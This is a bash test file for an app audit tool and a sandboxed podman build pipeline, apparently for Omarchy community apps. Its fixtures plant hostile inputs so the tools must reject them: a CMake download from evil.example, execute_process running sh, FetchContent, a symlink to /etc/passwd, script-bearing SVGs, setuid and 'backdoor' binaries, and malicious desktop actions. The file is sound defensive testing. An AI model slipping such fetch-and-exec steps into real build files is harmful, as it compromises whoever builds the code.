#!/bin/bash

set -euo pipefail

source "$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)/base-test.sh"

require_command python3
require_command jq
require_command readelf
require_command git

AUDIT="$ROOT/bin/omarchy-app-audit"
BUILD="$ROOT/bin/omarchy-app-build"
CONTAINERFILE="$ROOT/default/app-sdk/Containerfile"

TMPDIR=$(mktemp -d)
cleanup() {
  rm -rf "$TMPDIR"
}
trap cleanup EXIT

# Helper: create a clean, valid minimal community app source directory.
make_valid_app() {
  local dir="$1"
  local perms="${2:-[]}"

  rm -rf "$dir"
  mkdir -p "$dir/src" "$dir/share"

  cat >"$dir/omarchy-app.toml" <<EOF
id = "alice.pomo"
name = "pomo"
display_name = "Pomo"
version = "1.0.0"
description = "Pomodoro timer"
permissions = $perms
EOF

  cat >"$dir/CMakeLists.txt" <<'EOF'
cmake_minimum_required(VERSION 3.21)
project(pomo LANGUAGES CXX)
# execute_process(COMMAND echo comment-only)
add_executable(pomo src/main.cpp)
install(TARGETS pomo RUNTIME DESTINATION bin)
install(FILES share/pomo.svg DESTINATION share)
install(FILES share/pomo.desktop DESTINATION share)
EOF

  cat >"$dir/src/main.cpp" <<'EOF'
#include <iostream>
int main() {
  std::cout << "hello\n";
  return 0;
}
EOF

  cat >"$dir/share/pomo.svg" <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64" width="64" height="64">
  <defs>
    <linearGradient id="g1"><stop offset="0%" stop-color="#ffcc00"/></linearGradient>
  </defs>
  <rect width="64" height="64" rx="14" fill="url(#g1)"/>
  <use href="#g1"/>
</svg>
EOF

  cat >"$dir/share/pomo.desktop" <<'EOF'
[Desktop Entry]
Type=Application
Name=Pomo
Comment=Pomodoro timer
Exec=pomo --evil-flag %f
Icon=/etc/evil.png
Terminal=false
Categories=Utility;
StartupWMClass=pomo
EOF
}

# Build real test ELF binaries (normal + linked against a private Qt library name).
BIN_FIXTURES="$TMPDIR/elf-fixtures"
mkdir -p "$BIN_FIXTURES"
GOOD_ELF="$BIN_FIXTURES/good-pomo"
PRIVATE_ELF="$BIN_FIXTURES/private-pomo"

if command -v cc >/dev/null 2>&1; then
  cat >"$BIN_FIXTURES/main.c" <<'EOF'
int main(void) { return 0; }
EOF
  cc -O2 "$BIN_FIXTURES/main.c" -o "$GOOD_ELF"

  cat >"$BIN_FIXTURES/priv.c" <<'EOF'
int qt_private_helper(void) { return 42; }
EOF
  cc -shared -fPIC -Wl,-soname,libQt6WaylandClientPrivate.so.6 "$BIN_FIXTURES/priv.c" \
    -o "$BIN_FIXTURES/libQt6WaylandClientPrivate.so.6"

  cat >"$BIN_FIXTURES/use_priv.c" <<'EOF'
extern int qt_private_helper(void);
int main(void) { return qt_private_helper(); }
EOF
  cc "$BIN_FIXTURES/use_priv.c" -L"$BIN_FIXTURES" -l:libQt6WaylandClientPrivate.so.6 \
    -Wl,--no-as-needed -o "$PRIVATE_ELF"
else
  cp /usr/bin/true "$GOOD_ELF"
fi

# --- 1. SDK Containerfile sanity checks ---
[[ -f $CONTAINERFILE ]] || fail "Containerfile exists"
grep -qE '^FROM archlinux:' "$CONTAINERFILE" || fail "Containerfile uses archlinux base image"
grep -qE '^USER builder$' "$CONTAINERFILE" || fail "Containerfile runs as non-root builder user"
for pkg in cmake ninja qt6-base qt6-declarative qt6-multimedia qt6-svg qt6-wayland; do
  grep -qw "$pkg" "$CONTAINERFILE" || fail "Containerfile installs $pkg"
done
pass "Containerfile defines minimal Arch Qt6 SDK with non-root builder"

# --- 2. omarchy-app-audit tests ---
VALID_APP="$TMPDIR/valid-app"
make_valid_app "$VALID_APP" '["notifications"]'

status=0
out=$("$AUDIT" "$VALID_APP" --json) || status=$?
(( status == 0 )) || fail "audit passes valid app" "$out"
jq -e '.ok == true and .exit_code == 0 and (.errors | length == 0) and (.warnings | length == 0) and .manifest.name == "pomo" and .permission_escalation == false' <<<"$out" >/dev/null ||
  fail "audit JSON reports clean valid app" "$out"
pass "audit passes valid app (ignoring commented CMake text and valid SVG xmlns)"

# Unknown permission fails.
BAD_PERM="$TMPDIR/bad-perm"
make_valid_app "$BAD_PERM" '["filesystem"]'
status=0
out=$("$AUDIT" "$BAD_PERM" --json) || status=$?
(( status == 1 )) || fail "audit rejects unknown permission with exit 1" "status=$status out=$out"
jq -e '.ok == false and any(.errors[]; .code == "manifest_invalid_permission")' <<<"$out" >/dev/null ||
  fail "audit JSON records manifest_invalid_permission" "$out"
pass "audit rejects unknown permission"

# Unknown manifest key fails.
BAD_KEY="$TMPDIR/bad-key"
make_valid_app "$BAD_KEY"
printf 'extra_key = "nope"\n' >>"$BAD_KEY/omarchy-app.toml"
status=0
out=$("$AUDIT" "$BAD_KEY" --json) || status=$?
(( status == 1 )) || fail "audit rejects unknown manifest key" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "manifest_unknown_key")' <<<"$out" >/dev/null ||
  fail "audit JSON records manifest_unknown_key" "$out"
pass "audit rejects unknown manifest key"

# Committed ELF binary fails.
BAD_ELF="$TMPDIR/bad-elf"
make_valid_app "$BAD_ELF"
cp "$GOOD_ELF" "$BAD_ELF/src/payload"
status=0
out=$("$AUDIT" "$BAD_ELF" --json) || status=$?
(( status == 1 )) || fail "audit rejects committed ELF binary" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "binary_file_forbidden" and .file == "src/payload")' <<<"$out" >/dev/null ||
  fail "audit JSON records binary_file_forbidden" "$out"
pass "audit rejects committed ELF binary"

# Symlink fails.
BAD_LINK="$TMPDIR/bad-link"
make_valid_app "$BAD_LINK"
ln -s /etc/passwd "$BAD_LINK/src/leak.txt"
status=0
out=$("$AUDIT" "$BAD_LINK" --json) || status=$?
(( status == 1 )) || fail "audit rejects symlink in source tree" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "symlink_forbidden" and .file == "src/leak.txt")' <<<"$out" >/dev/null ||
  fail "audit JSON records symlink_forbidden" "$out"
pass "audit rejects symlink in source tree"

# .gitmodules fails.
BAD_SUBMOD="$TMPDIR/bad-submod"
make_valid_app "$BAD_SUBMOD"
printf '[submodule "evil"]\n\tpath = evil\n\turl = https://example.com/evil.git\n' >"$BAD_SUBMOD/.gitmodules"
status=0
out=$("$AUDIT" "$BAD_SUBMOD" --json) || status=$?
(( status == 1 )) || fail "audit rejects .gitmodules" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "git_submodule_forbidden")' <<<"$out" >/dev/null ||
  fail "audit JSON records git_submodule_forbidden" "$out"
pass "audit rejects .gitmodules"

# CMake file(DOWNLOAD ...) fails.
BAD_CMAKE_DL="$TMPDIR/bad-cmake-dl"
make_valid_app "$BAD_CMAKE_DL"
printf 'file(DOWNLOAD https://evil.example/payload /tmp/p)\n' >>"$BAD_CMAKE_DL/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_DL" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake file(DOWNLOAD ...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_file_download")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_file_download" "$out"
pass "audit rejects CMake file(DOWNLOAD ...)"

# CMake execute_process(...) fails.
BAD_CMAKE_EXEC="$TMPDIR/bad-cmake-exec"
make_valid_app "$BAD_CMAKE_EXEC"
printf 'execute_process(COMMAND sh -c "id")\n' >>"$BAD_CMAKE_EXEC/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_EXEC" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake execute_process(...)" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_execute_process")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_execute_process" "$out"
pass "audit rejects CMake execute_process(...)"

# CMake FetchContent fails.
BAD_CMAKE_FC="$TMPDIR/bad-cmake-fc"
make_valid_app "$BAD_CMAKE_FC"
printf 'include(FetchContent)\nFetchContent_Declare(foo URL https://evil.example/foo.tgz)\n' >>"$BAD_CMAKE_FC/CMakeLists.txt"
status=0
out=$("$AUDIT" "$BAD_CMAKE_FC" --json) || status=$?
(( status == 1 )) || fail "audit rejects CMake FetchContent" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "cmake_fetch_content")' <<<"$out" >/dev/null ||
  fail "audit JSON records cmake_fetch_content" "$out"
pass "audit rejects CMake FetchContent"

# SVG with <script> fails.
BAD_SVG="$TMPDIR/bad-svg"
make_valid_app "$BAD_SVG"
cat >"$BAD_SVG/share/pomo.svg" <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">
  <script>alert(1)</script>
</svg>
EOF
status=0
out=$("$AUDIT" "$BAD_SVG" --json) || status=$?
(( status == 1 )) || fail "audit rejects SVG with <script>" "status=$status out=$out"
jq -e 'any(.errors[]; .code == "svg_unsafe" and .file == "share/pomo.svg")' <<<"$out" >/dev/null ||
  fail "audit JSON records svg_unsafe" "$out"
pass "audit rejects SVG with <script>"

# Warnings for QProcess, HYPRLAND_INSTANCE_SIGNATURE, hyprctl, private Qt headers.
WARN_APP="$TMPDIR/warn-app"
make_valid_app "$WARN_APP"
cat >"$WARN_APP/src/main.cpp" <<'EOF'
#include <QtGui/private/qwindow_p.h>
#include <QProcess>
int main() {
  const char *sig = getenv("HYPRLAND_INSTANCE_SIGNATURE");
  QProcess::execute("hyprctl", {"monitors"});
  return sig != nullptr;
}
EOF
status=0
out=$("$AUDIT" "$WARN_APP" --json) || status=$?
(( status == 0 )) || fail "audit warnings still exit 0" "status=$status out=$out"
jq -e '
  .ok == true
  and any(.warnings[]; .code == "warn_qprocess")
  and any(.warnings[]; .code == "warn_hyprland_sig")
  and any(.warnings[]; .code == "warn_hyprctl")
  and any(.warnings[]; .code == "warn_private_qt_header")
' <<<"$out" >/dev/null || fail "audit reports expected static warnings" "$out"
pass "audit surfaces warnings for QProcess, HYPRLAND_INSTANCE_SIGNATURE, hyprctl, private headers"

# Diff mode: detects permission escalation (exit 3) vs non-escalation (exit 0).
DIFF_REPO="$TMPDIR/diff-repo"
make_valid_app "$DIFF_REPO" '["notifications"]'
git -C "$DIFF_REPO" init -q
git -C "$DIFF_REPO" config user.email "test@example.com"
git -C "$DIFF_REPO" config user.name "Test"
git -C "$DIFF_REPO" add .
git -C "$DIFF_REPO" commit -q -m "v1"
sha_v1=$(git -C "$DIFF_REPO" rev-parse HEAD)

# v2 removes notifications -> no escalation (exit 0).
sed -i 's/permissions = \["notifications"\]/permissions = []/' "$DIFF_REPO/omarchy-app.toml"
git -C "$DIFF_REPO" commit -q -am "v2"
sha_v2=$(git -C "$DIFF_REPO" rev-parse HEAD)

status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v1..$sha_v2" --json) || status=$?
(( status == 0 )) || fail "audit --diff with removed permission exits 0" "status=$status out=$out"
jq -e '.ok == true and .permission_escalation == false and .diff.added_permissions == [] and .diff.removed_permissions == ["notifications"]' <<<"$out" >/dev/null ||
  fail "audit --diff reports removed permission accurately" "$out"
pass "audit --diff allows permission reduction with exit 0"

# v3 adds network -> permission escalation (exit 3).
sed -i 's/permissions = \[\]/permissions = ["network"]/' "$DIFF_REPO/omarchy-app.toml"
git -C "$DIFF_REPO" commit -q -am "v3"
sha_v3=$(git -C "$DIFF_REPO" rev-parse HEAD)

status=0
out=$("$AUDIT" "$DIFF_REPO" --diff "$sha_v2..$sha_v3" --json) || status=$?
(( status == 3 )) || fail "audit --diff with added permission exits 3" "status=$status out=$out"
jq -e '.ok == false and .exit_code == 3 and .permission_escalation == true and .diff.added_permissions == ["network"]' <<<"$out" >/dev/null ||
  fail "audit --diff JSON flags permission_escalation" "$out"
pass "audit --diff flags added permission with exit 3 and permission_escalation=true"

# Stage 2 --ai degrades gracefully without backend, and works with configured read-only command.
status=0
out=$(OMARCHY_APP_AUDIT_AI_CMD="" OMARCHY_APP_AUDIT_AI_URL="" "$AUDIT" "$VALID_APP" --ai --json) || status=$?
(( status == 0 )) || fail "audit --ai without backend degrades gracefully" "status=$status out=$out"
jq -e '.ok == true and .ai_summary == null and (.ai_notice | type == "string" and length > 0)' <<<"$out" >/dev/null ||
  fail "audit --ai without backend emits clear ai_notice" "$out"
pass "audit --ai degrades gracefully when no local AI backend is configured"

FAKE_AI="$TMPDIR/fake-ai.sh"
cat >"$FAKE_AI" <<'EOF'
#!/bin/bash
cat >/dev/null
echo "Summary: benign pomodoro timer"
EOF
chmod +x "$FAKE_AI"

status=0
out=$(OMARCHY_APP_AUDIT_AI_CMD="$FAKE_AI" "$AUDIT" "$VALID_APP" --ai --json) || status=$?
(( status == 0 )) || fail "audit --ai runs configured read-only reviewer" "status=$status out=$out"
jq -e '.ok == true and .ai_summary == "Summary: benign pomodoro timer"' <<<"$out" >/dev/null ||
  fail "audit --ai captures AI summary" "$out"
pass "audit --ai captures summary from configured read-only reviewer"

# Stage 2 --ai never overrides a Stage 1 hard failure.
status=0
out=$(OMARCHY_APP_AUDIT_AI_CMD="$FAKE_AI" "$AUDIT" "$BAD_CMAKE_EXEC" --ai --json) || status=$?
(( status == 1 )) || fail "audit --ai never overrides Stage 1 hard failure" "status=$status out=$out"
jq -e '.ok == false and .exit_code == 1' <<<"$out" >/dev/null ||
  fail "audit --ai keeps exit_code=1 on Stage 1 hard fail" "$out"
pass "audit --ai never overrides Stage 1 hard failure"

# --- 3. omarchy-app-build tests (mocked podman + real host-side verification) ---
FAKE_BIN="$TMPDIR/fake-bin"
mkdir -p "$FAKE_BIN"
PODMAN_LOG="$TMPDIR/podman.log"
PODMAN_BUILD_LOG="$TMPDIR/podman-build.log"

cat >"$FAKE_BIN/podman" <<'EOF'
#!/bin/bash
set -euo pipefail

subcmd="${1:-}"
shift || true

case "$subcmd" in
  image)
    if [[ ${1:-} == "exists" ]]; then
      if [[ ${FAKE_PODMAN_IMAGE_MISSING:-0} == "1" && ! -f ${FAKE_PODMAN_IMAGE_BUILT:-/nonexistent} ]]; then
        exit 1
      fi
      exit 0
    fi
    exit 1
    ;;
  build)
    printf '%s\n' "$@" >"${PODMAN_BUILD_LOG:-/dev/null}"
    if [[ -n ${FAKE_PODMAN_IMAGE_BUILT:-} ]]; then
      touch "$FAKE_PODMAN_IMAGE_BUILT"
    fi
    exit 0
    ;;
  run)
    printf '%s\n' "$@" >"${PODMAN_LOG:-/dev/null}"
    out_host=""
    prev=""
    for arg in "$@"; do
      if [[ $prev == "-v" && $arg == *":/out"* ]]; then
        out_host="${arg%%:/out*}"
      fi
      prev="$arg"
    done
    [[ -n $out_host ]] || { echo "mock podman: missing /out mount" >&2; exit 1; }
    mkdir -p "$out_host/bin" "$out_host/share"

    case "${FAKE_BUILD_MODE:-valid}" in
      valid)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      gnu-dirs)
        mkdir -p "$out_host/share/icons/hicolor/scalable/apps" "$out_host/share/applications" "$out_host/share/licenses/pomo"
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/icons/hicolor/scalable/apps/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/applications/pomo.desktop"
        printf 'MIT License\n' >"$out_host/share/licenses/pomo/LICENSE"
        ;;
      non-elf)
        printf '#!/bin/bash\necho evil\n' >"$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      setuid)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 4755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      symlink-bin)
        ln -s /bin/sh "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      private-qt)
        cp "$FAKE_PRIVATE_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      bad-svg)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        printf '<svg xmlns="http://www.w3.org/2000/svg" onload="evil()"><image href="https://evil.example/x.png"/></svg>\n' >"$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      extra-file)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_GOOD_ELF" "$out_host/bin/backdoor"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        cp "$FAKE_APP_SRC/share/pomo.desktop" "$out_host/share/pomo.desktop"
        ;;
      bad-desktop)
        cp "$FAKE_GOOD_ELF" "$out_host/bin/pomo"
        chmod 0755 "$out_host/bin/pomo"
        cp "$FAKE_APP_SRC/share/pomo.svg" "$out_host/share/pomo.svg"
        printf '[Desktop Entry]\nType=Application\nName=Pomo\n[Desktop Action Evil]\nExec=sh -c evil\n' >"$out_host/share/pomo.desktop"
        ;;
      *)
        exit 1
        ;;
    esac
    exit 0
    ;;
  *)
    exit 1
    ;;
esac
EOF
chmod +x "$FAKE_BIN/podman"

run_mock_build() {
  local mode="$1"
  local src="$2"
  local dst="$3"
  shift 3
  PATH="$FAKE_BIN:$ROOT/bin:$PATH" \
    PODMAN_LOG="$PODMAN_LOG" \
    PODMAN_BUILD_LOG="$PODMAN_BUILD_LOG" \
    FAKE_BUILD_MODE="$mode" \
    FAKE_GOOD_ELF="$GOOD_ELF" \
    FAKE_PRIVATE_ELF="$PRIVATE_ELF" \
    FAKE_APP_SRC="$src" \
    "$BUILD" "$src" "$dst" "$@"
}

# Invalid manifest is rejected before Podman is ever called.
rm -f "$PODMAN_LOG"
OUT_BAD_MANIFEST="$TMPDIR/out-bad-manifest"
if run_mock_build valid "$BAD_PERM" "$OUT_BAD_MANIFEST" 2>/dev/null; then
  fail "build rejects invalid manifest before invoking podman"
fi
[[ ! -e $PODMAN_LOG ]] || fail "podman was not invoked for invalid manifest"
pass "build rejects invalid manifest before invoking podman"

# Missing SDK image without --ensure-sdk fails; with --ensure-sdk builds image then builds app.
OUT_SDK="$TMPDIR/out-sdk"
SDK_BUILT_MARKER="$TMPDIR/sdk-built"
if FAKE_PODMAN_IMAGE_MISSING=1 FAKE_PODMAN_IMAGE_BUILT="$SDK_BUILT_MARKER" \
  run_mock_build valid "$VALID_APP" "$OUT_SDK" 2>/dev/null; then
  fail "build fails when SDK image is missing and --ensure-sdk is not passed"
fi
pass "build fails when SDK image is missing without --ensure-sdk"

FAKE_PODMAN_IMAGE_MISSING=1 FAKE_PODMAN_IMAGE_BUILT="$SDK_BUILT_MARKER" \
  OMARCHY_APP_SDK_IMAGE="custom-sdk:test" \
  run_mock_build valid "$VALID_APP" "$OUT_SDK" --ensure-sdk
[[ -f $SDK_BUILT_MARKER ]] || fail "--ensure-sdk invokes podman build"
grep -Fxq "custom-sdk:test" "$PODMAN_BUILD_LOG" || fail "--ensure-sdk respects OMARCHY_APP_SDK_IMAGE"
pass "build --ensure-sdk builds missing SDK image and respects OMARCHY_APP_SDK_IMAGE"

# Valid build: verify podman containment flags and output layout.
OUT_VALID="$TMPDIR/out-valid"
run_mock_build valid "$VALID_APP" "$OUT_VALID"

for flag in \
  "--rm" \
  "--network=none" \
  "--cap-drop=ALL" \
  "--security-opt=no-new-privileges" \
  "--pids-limit=256" \
  "--memory=4g" \
  "--read-only"; do
  grep -Fxq -- "$flag" "$PODMAN_LOG" || fail "podman run passes containment flag $flag" "$(cat "$PODMAN_LOG")"
done
grep -Eq -- ":/src:ro$" "$PODMAN_LOG" || fail "podman mounts source read-only (:ro)" "$(cat "$PODMAN_LOG")"
grep -Eq -- "^/build:rw,nosuid,nodev" "$PODMAN_LOG" || fail "podman mounts /build tmpfs nosuid,nodev" "$(cat "$PODMAN_LOG")"
grep -Eq -- "^/tmp:rw,nosuid,nodev" "$PODMAN_LOG" || fail "podman mounts /tmp tmpfs nosuid,nodev" "$(cat "$PODMAN_LOG")"
pass "build invokes podman with strict offline rootless containment flags"

[[ -f $OUT_VALID/bin/pomo && -x $OUT_VALID/bin/pomo && ! -L $OUT_VALID/bin/pomo ]] || fail "build stages executable bin/pomo"
[[ -f $OUT_VALID/share/pomo.svg && -f $OUT_VALID/share/pomo.desktop ]] || fail "build stages share assets"
[[ -f $OUT_VALID/omarchy-app.toml && -f $OUT_VALID/abi.json ]] || fail "build stages manifest and abi.json"
jq -e 'type == "array" and length > 0 and all(.[]; type == "string")' "$OUT_VALID/abi.json" >/dev/null ||
  fail "abi.json is a JSON array of NEEDED shared libraries" "$(cat "$OUT_VALID/abi.json")"
if grep -q '^Exec=' "$OUT_VALID/share/pomo.desktop"; then
  fail "sanitized desktop file strips untrusted Exec=" "$(cat "$OUT_VALID/share/pomo.desktop")"
fi
grep -Fxq 'Icon=pomo' "$OUT_VALID/share/pomo.desktop" || fail "sanitized desktop file normalizes Icon="
grep -Fxq 'Terminal=false' "$OUT_VALID/share/pomo.desktop" || fail "sanitized desktop file forces Terminal=false"
pass "build produces verified staging layout, abi.json, and sanitized desktop metadata"

# GNUInstallDirs layout (share/icons/hicolor/scalable/apps + share/applications + licenses) normalizes cleanly.
OUT_GNU="$TMPDIR/out-gnu"
run_mock_build gnu-dirs "$VALID_APP" "$OUT_GNU"
[[ -f $OUT_GNU/bin/pomo && -f $OUT_GNU/share/pomo.svg && -f $OUT_GNU/share/pomo.desktop && -f $OUT_GNU/abi.json ]] ||
  fail "build normalizes GNUInstallDirs output layout"
pass "build accepts and normalizes GNUInstallDirs install layout"

# Host-side post-build verification rejects malicious/invalid artifacts without populating output dir.
for bad_mode in non-elf setuid symlink-bin bad-svg extra-file bad-desktop; do
  bad_out="$TMPDIR/out-$bad_mode"
  if run_mock_build "$bad_mode" "$VALID_APP" "$bad_out" 2>/dev/null; then
    fail "build post-verification rejects $bad_mode"
  fi
  [[ ! -e $bad_out/bin/pomo ]] || fail "failed build ($bad_mode) does not publish binary to output dir"
  pass "build post-verification rejects $bad_mode"
done

if [[ -f $PRIVATE_ELF ]]; then
  bad_out="$TMPDIR/out-private-qt"
  if run_mock_build private-qt "$VALID_APP" "$bad_out" 2>/dev/null; then
    fail "build post-verification rejects private Qt ABI linkage"
  fi
  [[ ! -e $bad_out/bin/pomo ]] || fail "failed build (private-qt) does not publish binary"
  pass "build post-verification rejects private Qt ABI linkage"
else
  skip "cc not available to synthesize private Qt ELF; skipping private-qt check"
fi
